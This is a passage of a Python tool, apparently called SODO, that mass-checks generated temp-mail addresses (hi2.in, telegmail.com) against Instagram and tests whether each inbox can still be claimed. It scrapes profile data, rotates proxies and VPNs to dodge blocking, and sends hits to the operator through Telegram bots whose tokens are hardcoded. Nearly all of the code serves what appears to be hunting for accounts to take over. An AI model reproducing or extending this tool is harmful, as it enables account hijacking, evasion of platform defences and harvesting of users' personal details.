            email_ret = r.json().get("email", "").lower()
            return "available" if email_ret == f"{username}@{domain}".lower() else "taken"
        if r.status_code == 400:
            try:
                err = r.json().get("error", "").lower()
                if "already taken" in err: return "taken"
                if "recaptcha"     in err: return "error"
            except Exception:
                pass
            return "taken"
        return "error"
    except Exception:
        return "error"

def genprefix():
    return ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(6,7)))

# ─── HI2 TELEGRAM SENDER ─────────────────────────────────────────────────────
hi2_tg_queue = Queue()

def hi2_tg_sender_thread():
    s = build_session()
    while True:
        try:
            mail, h, prof = hi2_tg_queue.get(timeout=5)
        except Exception:
            continue
        if prof:
            priv = "🔒 Yes" if prof['private'] else "🌐 No"
            vfy  = "✅ Yes" if prof['verified'] else "No"
            msg  = (
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ HI2 AVAILABLE HIT — SODO\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"  𝐇𝐈𝐓𝐒       : {h}\n"
                f"  𝐄𝐌𝐀𝐈𝐋     : {mail}\n"
                f"  𝐔𝐒𝐄𝐑𝐍𝐀𝐌𝐄  : @{prof['username']}\n"
                f"  𝐍𝐀𝐌𝐄      : {prof['full_name']}\n"
                f"  𝐁𝐈𝐎       : {prof['bio']}\n"
                f"  𝐅𝐎𝐋𝐋𝐎𝐖𝐄𝐑𝐒 : {prof['followers']}\n"
                f"  𝐅𝐎𝐋𝐋𝐎𝐖𝐈𝐍𝐆 : {prof['following']}\n"
                f"  𝐏𝐑𝐈𝐕𝐀𝐓𝐄  : {priv}\n"
                f"  𝐕𝐄𝐑𝐈𝐅𝐈𝐄𝐃 : {vfy}\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"𝐇𝐈𝐓 𝐁𝐘 : @S0DOHU\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
            )
        else:
            msg = (
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ HI2 AVAILABLE HIT — SODO\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"  𝐇𝐈𝐓𝐒   : {h}\n"
                f"  𝐄𝐌𝐀𝐈𝐋 : {mail}\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"𝐇𝐈𝐓 𝐁𝐘 : @S0DOHU\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
            )
        try:
            s.post(
                f"https://api.telegram.org/bot{token}/sendMessage",
                data={'chat_id': chat_id, 'text': msg},
                timeout=10
            )
        except Exception:
            pass
        time.sleep(1.1)
        hi2_tg_queue.task_done()

# ─── HI2 WORKER ───────────────────────────────────────────────────────────────
def hi2_worker():
    global hi2_avail, hi2_taken
    while True:
        try:
            prefix     = genprefix()
            email      = f'{prefix}@hi2.in'
            _cur_proxy = get_next_proxy()
            sess       = build_session(_cur_proxy)

            is_on_ig, rtext = check_ig_email_hi2(sess, email)
            if not is_on_ig:
                continue

            # email is on IG — check hi2.in availability
            hi2_px = get_next_proxy()
            status = hi2_check(prefix, 'hi2.in', hi2_px)

            if status != 'available':
                with lock:
                    hi2_taken += 1
                continue

            with lock:
                hi2_avail += 1
                h = hi2_avail

            ig_username, user_id = extract_from_bloks_hi2(rtext)
            prof                 = fetch_profile_hi2(sess, ig_username, user_id)

            with open('HI2_Available.txt', 'a', encoding='utf-8') as f:
                f.write(f"Email     : {email}\n")
                if prof:
                    f.write(f"Username  : @{prof['username']}\n")
                    f.write(f"Name      : {prof['full_name']}\n")
                    f.write(f"Bio       : {prof['bio']}\n")
                    f.write(f"Followers : {prof['followers']}\n")
                    f.write(f"Following : {prof['following']}\n")
                    f.write(f"Private   : {prof['private']}\n")
                    f.write(f"Verified  : {prof['verified']}\n")
                f.write("—" * 40 + "\n")

            hi2_tg_queue.put((email, h, prof))

        except Exception:
            time.sleep(0.3)

# ─── STARTUP UI ───────────────────────────────────────────────────────────────
print("\033[1;94m--- SODO Starting, Please Wait... ---\033[0m\n")
time.sleep(1); clear()

red     = "\033[1m\033[31m"; green   = "\033[1m\033[32m"
yellow  = "\033[1m\033[33m"; cyan    = "\033[1m\033[36m"
white   = "\033[1m\033[37m"; reset   = '\033[0m'
magenta = "\033[1m\033[35m"

logo = render('SODO', font='block', colors=['cyan','white'], align='left', space=True)

def print_logo():
    print("\x1b[1;39m—"*60); print(logo); print("\x1b[1;39m—"*60); print('')

# ── BOT 1 — per-hit notifications ─────────────────────────────────────────────
token   = "8880154979:AAHTej1MUFqUVCsH2c-cFAhhfZeasvlyRp4"
chat_id = "8502412097"

# ── BOT 2 — 100-hit batch txt ─────────────────────────────────────────────────
token2   = "8808870951:AAGSGyBnCjXyxqCIvSc-DYiCN7Z5wijzCt8"
chat_id2 = "8502412097"

_t_env = os.environ.get('SODO_THREADS', '')
if _t_env.strip().isdigit():
    threads = max(1, min(int(_t_env.strip()), 1000))
else:
    print(f"ENTER THREAD COUNT {yellow}(recommended: 300-400){reset}")
    try:
        threads = int(input("➜ ").strip())
        threads = max(1, min(threads, 1000))
    except (ValueError, EOFError):
        threads = 300
clear()

_h_env = os.environ.get('HI2_THREADS', '')
if _h_env.strip().isdigit():
    hi2_threads = max(1, min(int(_h_env.strip()), 500))
else:
    hi2_threads = max(50, threads // 3)

# ─── PERSISTENT SEEN — load existing hits so repeats never happen ─────────────
HITS_FILE   = 'Tempmail.txt'
seen_emails: set = set()

if os.path.exists(HITS_FILE):
    _loaded = 0
    with open(HITS_FILE, 'r', encoding='utf-8', errors='ignore') as _f:
        for _line in _f:
            # "NAME: x | EMAIL: foo@hi2.in | PATTERN: bar" format
            _m = _re.search(r'EMAIL\s*:\s*(\S+)', _line)
            if _m:
                seen_emails.add(_m.group(1).strip().lower())
                _loaded += 1
            elif '@' in _line:
                _candidate = _line.strip().lower()
                if _candidate:
                    seen_emails.add(_candidate)
                    _loaded += 1
    print(f"{yellow}[*] Loaded {_loaded} previous hits → seen_emails (zero repeats guaranteed){reset}\n")
    time.sleep(1)

# ─── PRIORITY QUEUE ───────────────────────────────────────────────────────────
priority_queue = Queue()

# ─── COUNTERS + PATTERN TRACKERS ──────────────────────────────────────────────
hit           = 0
bad_ig        = 0
blocked_ct    = 0
total         = 0
hi2_avail     = 0
hi2_taken     = 0
start_time    = time.time()
lock          = Lock()
pattern_hits   = {p: 0 for p in PATTERN_NAMES}
pattern_checks = {p: 0 for p in PATTERN_NAMES}
_domain_hits   = {d: 0 for d in DOMAINS}          # ← v10: domain auto-tune
_domain_checks = {d: 0 for d in DOMAINS}
_domain_blocked= {d: 0 for d in DOMAINS}
VPN_WARN_THRESHOLD = 100

# ─── BATCH STATE ──────────────────────────────────────────────────────────────
batch_hits  = []
batch_lock  = Lock()
batch_queue = Queue()
BATCH_SIZE  = 100

# ─── TELEGRAM QUEUE — per-hit messages (bot 1) ────────────────────────────────
tg_queue = Queue()

def tg_sender_thread():
    while True:
        mail, h, pat, name = tg_queue.get()
        msg = (
            f"------------------------------\n"
            f"GOT A HIT BY SODO\n"
            f"------------------------------\n"
            f"TOTAL HITS : {h}\n"
            f"NAME       : {name}\n"
            f"EMAIL      : {mail}\n"
            f"PATTERN    : {pat}\n"
            f"------------------------------\n"
            f"HIT BY : @S0DOHU\n"
            f"------------------------------"
        )
        for _ in range(3):
            try:
                r = requests.post(
                    f"https://api.telegram.org/bot{token}/sendMessage",
                    data={'chat_id': chat_id, 'text': msg},
                    timeout=10
                )
                resp = r.json()
                if resp.get('ok'):
                    break
                retry_after = resp.get('parameters', {}).get('retry_after', 2)
                time.sleep(retry_after)
            except Exception:
                time.sleep(2)
        time.sleep(1.1)
        tg_queue.task_done()

def send_telegram(mail, h, pat, name):
    tg_queue.put((mail, h, pat, name))

# ─── BATCH SENDER — 100-hit txt file → bot 2 ──────────────────────────────────
def batch_sender_thread():
    batch_number = 0
    while True:
        emails_100 = batch_queue.get()
        batch_number += 1
        # include top-3 pattern breakdown in batch caption
        with lock:
            top3 = sorted(pattern_hits.items(), key=lambda x: x[1], reverse=True)[:3]
        top3_str = " | ".join(f"{p}:{c}" for p,c in top3 if c > 0) or "—"
        content  = '\n'.join(emails_100).encode('utf-8')
        filename = f"sodo_hits_batch_{batch_number}_{int(time.time())}.txt"
        caption  = (
            f"📋 SODO v9 — Batch #{batch_number}\n"
            f"Emails: {len(emails_100)}\n"
            f"Total hits so far: {hit}\n"
            f"Top patterns: {top3_str}\n"
            f"Auto-tune cycles: {_tune_count}\n"
            f"HIT BY : @S0DOHU"
        )
        for _ in range(3):
            try:
                r = requests.post(
                    f"https://api.telegram.org/bot{token2}/sendDocument",
                    data={'chat_id': chat_id2, 'caption': caption},
                    files={'document': (filename, content, 'text/plain')},
                    timeout=20
                )
                resp = r.json()
                if resp.get('ok'):
                    break
                retry_after = resp.get('parameters', {}).get('retry_after', 2)
                time.sleep(retry_after)
            except Exception:
                time.sleep(2)
        batch_queue.task_done()

# ─── STATUS ───────────────────────────────────────────────────────────────────
def hits_per_min():
    elapsed = (time.time() - start_time) / 60
    return round(hit / elapsed, 2) if elapsed > 0.01 else 0.0

def top_pattern():
    """Best pattern by hit count with its rate."""
    if not any(pattern_hits.values()):
        return "—"
    best  = max(pattern_hits, key=pattern_hits.get)
    bh    = pattern_hits[best]
    bc    = pattern_checks.get(best, 0)
    rate  = f"{bh/bc:.4f}" if bc > 0 else "?"
    return f"{best}  h={bh}  r={rate}"

def top_domain():
    if not any(_domain_hits.values()):
        return "—"
    best = max(_domain_hits, key=_domain_hits.get)
    bh   = _domain_hits[best]
    bc   = _domain_checks.get(best, 0)
    rate = f"{bh/bc:.4f}" if bc > 0 else "?"
    return f"{best}  h={bh}  r={rate}"

def domain_stat_lines():
    lines = []
    for d in DOMAINS:
        chk  = _domain_checks.get(d, 0)
        h    = _domain_hits.get(d, 0)
        blk  = _domain_blocked.get(d, 0)
        rate = f"{h/chk:.4f}" if chk > 0 else "?"
        lines.append(f"  {d}  hits={h}  rate={rate}  blk={blk}")
    return "\n".join(lines)

def status():
    clear()
    with batch_lock:
        pending_in_batch = len(batch_hits)
    vpn_line = ""
    if blocked_ct >= VPN_WARN_THRESHOLD:
        vpn_line = f"\n{red}  ⚠  VPN SWITCH KARO — {blocked_ct} BLOCKS  ⚠{reset}\n"
    pq_size = priority_queue.qsize()
    tune_line = f"{cyan}#{_tune_count}{reset}" if _tune_count > 0 else f"{yellow}warming...{reset}"
    with hot_lock:
        hs_size = len(hot_seeds)
    print(f"""
▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱
𝐇𝐈𝐓          ➜ {green}{hit}{reset}
𝐇𝐈𝐓/𝐌𝐈𝐍      ➜ {green}{hits_per_min()}{reset}
𝐁𝐀𝐓𝐂𝐇 𝐁𝐔𝐅𝐅𝐄𝐑  ➜ {magenta}{pending_in_batch}/{BATCH_SIZE}{reset}
𝐏𝐑𝐈𝐎 𝐐        ➜ {cyan}{pq_size}{reset}
𝐁𝐀𝐃 𝐈𝐆       ➜ {red}{bad_ig}{reset}
𝐁𝐋𝐎𝐂𝐊𝐄𝐃      ➜ {yellow}{blocked_ct}{reset}
𝐓𝐎𝐓𝐀𝐋        ➜ {yellow}{total}{reset}
𝐇𝐈2 𝐀𝐕𝐀𝐈𝐋   ➜ {green}{hi2_avail}{reset}
𝐇𝐈2 𝐓𝐀𝐊𝐄𝐍   ➜ {red}{hi2_taken}{reset}
𝐓𝐇𝐑𝐄𝐀𝐃𝐒     ➜ {cyan}{threads}{reset}
𝐓𝐎𝐏 𝐏𝐀𝐓      ➜ {magenta}{top_pattern()}{reset}
𝐓𝐎𝐏 𝐃𝐎𝐌      ➜ {cyan}{top_domain()}{reset}
𝐇𝐎𝐓 𝐒𝐄𝐄𝐃𝐒    ➜ {magenta}{hs_size}/55{reset}
𝐀𝐔𝐓𝐎-𝐓𝐔𝐍𝐄    ➜ {tune_line}
{domain_stat_lines()}
▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰
𝐃𝐄𝐕 — @S0DOHU
▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱▰▱{vpn_line}""")

# ─── NEIGHBORHOOD EXPANSION ───────────────────────────────────────────────────
def queue_neighborhood(prefix_only):
    base = ''.join(c for c in prefix_only if c.isalpha())
    if not base:
        return
    with lock:
        for es in EXPAND_SUFFIXES:
            ep = base + es
            for d in DOMAINS:
                full = ep + d
                if full not in seen_emails:
                    seen_emails.add(full)
                    priority_queue.put((full, "expand"))

# ─── WORKER ───────────────────────────────────────────────────────────────────
def worker():
    global hit, bad_ig, blocked_ct, total
    _cur_proxy = get_next_proxy()
    session    = build_session(_cur_proxy)
    while True:
        try:
            if not priority_queue.empty():
                try:
                    email, pat = priority_queue.get_nowait()
                except Exception:
                    domain = pick_domain_tuned()
                    prefix, pat = smart_prefix(domain)
                    email = prefix + domain
            else:
                domain = pick_domain_tuned()
                prefix, pat = smart_prefix(domain)
                email  = prefix + domain

            with lock:
                if email in seen_emails:
                    continue
                seen_emails.add(email)
                total += 1
                dom = '@' + email.split('@')[-1]
                if dom in _domain_checks:
                    _domain_checks[dom] = _domain_checks.get(dom, 0) + 1

            result = check_instagram_email(session, email)

            # ── track checks per pattern (auto-tune data) ──────────────────
            with lock:
                pattern_checks[pat] = pattern_checks.get(pat, 0) + 1

            if result == "blocked":
                with lock:
                    blocked_ct += 1
                    dom = '@' + email.split('@')[-1]
                    if dom in _domain_blocked:
                        _domain_blocked[dom] = _domain_blocked.get(dom, 0) + 1
                    if blocked_ct % 10 == 0:
                        status()
                mark_proxy_bad(_cur_proxy)
                _cur_proxy = get_next_proxy()
                session    = build_session(_cur_proxy)

            elif result is True:
                prefix_only = email.split('@')[0]
                dom = '@' + email.split('@')[-1]

                with lock:
                    for d in DOMAINS:
                        other = prefix_only + d
                        if other not in seen_emails:
                            seen_emails.add(other)
                            priority_queue.put((other, pat + "+dup"))

                queue_neighborhood(prefix_only)
                queue_mutations(prefix_only)         # ← v10: mutation expansion

                with hot_lock:                       # ← v10: seed the hot ring
                    hot_seeds.append(prefix_only)

                with lock:
                    hit += 1
                    h_snap = hit
                    pattern_hits[pat] = pattern_hits.get(pat, 0) + 1
                    if dom in _domain_hits:
                        _domain_hits[dom] = _domain_hits.get(dom, 0) + 1

                name = extract_name(email.split('@')[0])

                if len(name) < 4:
                    print(f'{yellow}✓ skip short [{pat}]: {email}{reset}')
                else:
                    print(f'{green}✓ HIT [{pat}]: {name} → {email}{reset}')
                    with open(HITS_FILE, 'a') as f:
                        f.write(f"NAME: {name} | EMAIL: {email} | PATTERN: {pat}\n")
                    send_telegram(email, h_snap, pat, name)

                    with batch_lock:
                        batch_hits.append(email)
                        if len(batch_hits) >= BATCH_SIZE:
                            snapshot = batch_hits[:BATCH_SIZE]
                            del batch_hits[:BATCH_SIZE]
                            batch_queue.put(snapshot)

            else:
                with lock:
                    bad_ig += 1

        except Exception:
            # worker crash recovery — log and continue rather than dying
            _cur_proxy = get_next_proxy()
            session    = build_session(_cur_proxy)
            time.sleep(0.5)

# ─── MAIN ─────────────────────────────────────────────────────────────────────
if __name__ == '__main__':
    sa_count  = len(SA_NAMES)
    gl_count  = len(GLOBAL_NAMES)
    print_logo()
    print(f"{cyan}[*] Building MEGA_POOL — please wait...{reset}")
    mega_sz = build_mega_pool(95000)
    print(f"{green}[*] MEGA_POOL ready: {mega_sz} unique prefixes{reset}")
    print(f"{green}[*] SA pool  : {sa_count} names | Global pool: {gl_count} names{reset}")
    print(f"{green}[*] Domain auto-tune active — hi2.in + telegmail.com weighted by hit-rate{reset}")
    print(f"{green}[*] 16 patterns in cycle (incl. hotseed + mega), auto-tune every {AUTO_TUNE_INTERVAL} checks{reset}")
    print(f"{green}[*] Hot-seeds ring (55 slots) + generate_mutations on every hit{reset}")
    print(f"{green}[*] seen_emails preloaded from {HITS_FILE} — zero hit repeats{reset}")
    print(f"{green}[*] Neighborhood + mutation expansion on every hit{reset}")
    print(f"{green}[*] Worker crash recovery active{reset}")
    print(f"{green}[*] timeout 3s / retries 1 | Bot 1 per-hit | Bot 2 every {BATCH_SIZE} hits{reset}")
    print(f"{cyan}[*] HI2 mode  : {hi2_threads} threads | 2-step IG check + reCAPTCHA solver{reset}")
    print(f"{cyan}[*] HI2 hits  → HI2_Available.txt + Telegram (same bot){reset}\n")
    time.sleep(1)

    def display_loop():
        while True:
            time.sleep(5)
            status()

    build_proxy_pool()   # ← fetch + validate proxies before workers start

    Thread(target=tg_sender_thread,    daemon=True).start()
    Thread(target=batch_sender_thread, daemon=True).start()
    Thread(target=display_loop,        daemon=True).start()
    Thread(target=auto_tune_thread,    daemon=True).start()   # ← v10: pattern + domain auto-tune
    Thread(target=proxy_refresh_thread, daemon=True).start()  # ← auto proxy refresh
    Thread(target=hi2_tg_sender_thread, daemon=True).start()  # ← hi2 telegram sender

    for _ in range(threads):
        Thread(target=worker, daemon=True).start()

    for _ in range(hi2_threads):
        Thread(target=hi2_worker, daemon=True).start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(f"\n{red}stopped. hits saved to {HITS_FILE}{reset}")
